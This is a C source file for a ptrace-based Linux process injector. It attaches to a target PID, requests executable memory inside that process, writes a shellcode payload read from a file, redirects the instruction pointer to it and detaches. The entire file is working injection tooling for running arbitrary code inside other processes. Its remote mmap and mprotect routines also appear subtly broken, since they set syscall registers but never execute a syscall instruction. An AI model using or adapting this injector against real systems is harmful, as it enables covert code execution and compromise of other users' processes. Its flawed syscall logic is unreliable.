#include <errno.h>
#include <limits.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/ptrace.h>
#include <sys/wait.h>
#include <sys/user.h>
#include <sys/syscall.h>
#include <sys/mman.h>
#include <unistd.h>

#include "injector.h"

int loadPayloadFile(const char *path, unsigned char **payload,
                    size_t *payload_size)
{
  FILE *file = fopen(path, "rb");
  long file_size;

  if (file == NULL)
  {
    perror("Failed to open payload file");
    return 1;
  }

  if (fseek(file, 0, SEEK_END) != 0 ||
      (file_size = ftell(file)) <= 0 ||
      fseek(file, 0, SEEK_SET) != 0)
  {
    fprintf(stderr, "Error: Failed to determine payload size\n");
    fclose(file);
    return 1;
  }

  *payload_size = (size_t)file_size;
  *payload = malloc(*payload_size);
  if (*payload == NULL)
  {
    fprintf(stderr, "Error: Memory allocation failed\n");
    fclose(file);
    return 1;
  }

  if (fread(*payload, 1, *payload_size, file) != *payload_size)
  {
    fprintf(stderr, "Error: Failed to read complete payload file\n");
    free(*payload);
    *payload = NULL;
    fclose(file);
    return 1;
  }

  fclose(file);
  return 0;
}

int add2NopTOPayload(unsigned char **payload, size_t *payload_size)
{
  unsigned char *expanded;

  if (payload == NULL || *payload == NULL || payload_size == NULL ||
      *payload_size > (size_t)-1 - 2)
  {
    fprintf(stderr, "Error: Invalid payload or payload size\n");
    return 1;
  }

  expanded = realloc(*payload, *payload_size + 2);
  if (expanded == NULL)
  {
    fprintf(stderr, "Error: Failed to expand payload for NOP prefix\n");
    return 1;
  }

  memmove(expanded + 2, expanded, *payload_size);
  expanded[0] = 0x90;
  expanded[1] = 0x90;

  *payload = expanded;
  *payload_size += 2;
  return 0;
}

int remoteMmap(pid_t pid, size_t size, unsigned long *address)
{
  struct user_regs_struct regs, original_regs;

  // Save original registers
  if (getRegisters(pid, &original_regs) != 0)
    return 1;

  // Prepare registers for mmap syscall
  regs = original_regs;
  regs.rax = SYS_mmap;
  regs.rdi = 0;
  regs.rsi = size;
  regs.rdx = PROT_READ | PROT_WRITE | PROT_EXEC;
  regs.r10 = MAP_PRIVATE | MAP_ANONYMOUS;
  regs.r8 = -1;
  regs.r9 = 0;

  if (setRegs(pid, &regs) != 0)
    return 1;

  // Execute the syscall by continuing the process
  if (processContinue(pid) != 0){
    return 1;
  }
   
  int status;
  if (waitpid(pid, &status, 0) == -1) {
    perror("waitpid");
    return 1;
  }

  // Get the return value from rax (the address returned by mmap)
  if (getRegisters(pid, &regs) != 0)
    return 1;
  *address = regs.rax;

  // Restore original registers
  if (setRegs(pid, &original_regs) != 0)
    return 1;

  return 0;
}

int remoteMprotect(pid_t pid, unsigned long address, size_t size, int protection)
{
  struct user_regs_struct regs, original_regs;

  // Save original registers
  if (getRegisters(pid, &original_regs) != 0)
    return 1;

  // Prepare registers for mprotect syscall
  regs = original_regs;
  regs.rax = SYS_mprotect;
  regs.rdi = address;
  regs.rsi = size;
  regs.rdx = protection;

  if (setRegs(pid, &regs) != 0)
    return 1;

  // Execute the syscall by continuing the process
  if (processContinue(pid) != 0){
    return 1;
  }
   
  if (waitpid(pid, NULL, 0) == -1) {
    perror("waitpid");
    return 1;
  }

  // Restore original registers
  if (setRegs(pid, &original_regs) != 0)
    return 1;

  return 0;
}

int processContinue(pid_t pid)
{
  if (ptrace(PTRACE_CONT, pid, NULL, NULL) == -1)
  {
    perror("ptrace CONT failed");
    return 1;
  }
  return 0;
}

int attachToProcess(pid_t pid)
{
  if (ptrace(PTRACE_ATTACH, pid, NULL, NULL) == -1)
  {
    perror("ptrace ATTACH failed");
    return 1;
  }

  int status;
  if (waitpid(pid, &status, 0) == -1) {
    perror("waitpid");
    return 1;
  }
  return 0;
}

int writePayloadToProcess(pid_t pid, const unsigned char *payload,
                          size_t payload_size, unsigned long address)
{
  for (size_t i = 0; i < payload_size; i += sizeof(long))
  {
    long word = 0;
    size_t remaining = payload_size - i;
    size_t count = remaining < sizeof(word) ? remaining : sizeof(word);

    memcpy(&word, payload + i, count);
    if (ptrace(PTRACE_POKETEXT, pid, address + i, word) == -1)
    {
      perror("ptrace POKETEXT failed");
      return 1;
    }
  }
  return 0;
}

void logProcessInfo(pid_t pid, unsigned long address, size_t payload_size)
{
  printf("Target PID: %d\n", pid);
  printf("Payload address: 0x%lx\n", address);
  printf("Payload size: %zu bytes\n", payload_size);
}

int detachFromProcess(pid_t pid)
{
  if (ptrace(PTRACE_DETACH, pid, NULL, NULL) == -1)
  {
    perror("ptrace DETACH failed");
    return 1;
  }
  return 0;
}

int getRegisters(pid_t pid, struct user_regs_struct *regs)
{
  if (ptrace(PTRACE_GETREGS, pid, NULL, regs) == -1)
  {
    perror("ptrace GETREGS failed");
    return 1;
  }
  return 0;
}

int setRegs(pid_t pid, struct user_regs_struct *regs)
{
  if (ptrace(PTRACE_SETREGS, pid, NULL, regs) == -1)
  {
    perror("ptrace SETREGS failed");
    return 1;
  }
  return 0;
}

int parsePid(pid_t *pid, char **argv)
{
  errno = 0;
  char *pid_end;
  long parsed_pid;

  parsed_pid = strtol(argv[2], &pid_end, 10);
  if (errno != 0 || *argv[2] == '\0' || *pid_end != '\0' ||
      parsed_pid <= 0 || parsed_pid > INT_MAX)
  {
    fprintf(stderr, "Error: Invalid PID: %s\n", argv[2]);
    return 1;
  }
  *pid = (pid_t)parsed_pid;
  return 0;
}

int main(int argc, char **argv)
{
  pid_t pid;
  unsigned long address = 0;
  unsigned char *payload = NULL;
  size_t payload_size;
  struct user_regs_struct regs;

  if (argc != 3)
  {
    fprintf(stderr, "Usage: %s <payload.bin> <pid>\n", argv[0]);
    return 1;
  }

  if (loadPayloadFile(argv[1], &payload, &payload_size) != 0)
    return 1;

  if (add2NopTOPayload(&payload, &payload_size) != 0)
  {
    free(payload);
    return 1;
  }

  if (parsePid(&pid, argv) != 0)
  {
    free(payload);
    return 1;
  }
  

  if (attachToProcess(pid) != 0) {
    fprintf(stderr, "Failed to attach to process\n");
    return 1;
  }
  printf("Attached to process %d\n", pid);

  if (remoteMmap(pid, payload_size, &address) != 0) {
    fprintf(stderr, "Failed to allocate memory in remote process\n");
    return 1;
  }
  printf("Allocated memory at address 0x%lx\n", address);

  if (remoteMprotect(pid, address, payload_size, PROT_READ | PROT_WRITE | PROT_EXEC) != 0) {
    fprintf(stderr, "Failed to set memory protection\n");
    return 1;
  }
  printf("Set memory protection to PROT_READ | PROT_WRITE | PROT_EXEC\n");

  logProcessInfo(pid, address, payload_size);

  if (writePayloadToProcess(pid, payload, payload_size, address) != 0) {
    fprintf(stderr, "Failed to write payload\n");
    return 1;
  }
  printf("Payload written to process memory\n");

  if (getRegisters(pid, &regs) != 0) {
    fprintf(stderr, "Failed to get registers\n");
    return 1;
  }
  printf("Retrieved registers\n");
  regs.rip = address;

  if (setRegs(pid, &regs) != 0) {
    fprintf(stderr, "Failed to set registers\n");
    return 1;
  }
  printf("Set instruction pointer to payload address\n");

  if (processContinue(pid) != 0) {
    fprintf(stderr, "Failed to continue process\n");
    return 1;
  }
  printf("Process continued, payload should be executing\n");

  if (detachFromProcess(pid) != 0) {
    fprintf(stderr, "Failed to detach from process\n");
    return 1;
  }
  printf("Detached from process %d\n", pid);
 
  printf("Injection complete for PID %d\n", pid);
  free(payload);

  return 0;
}
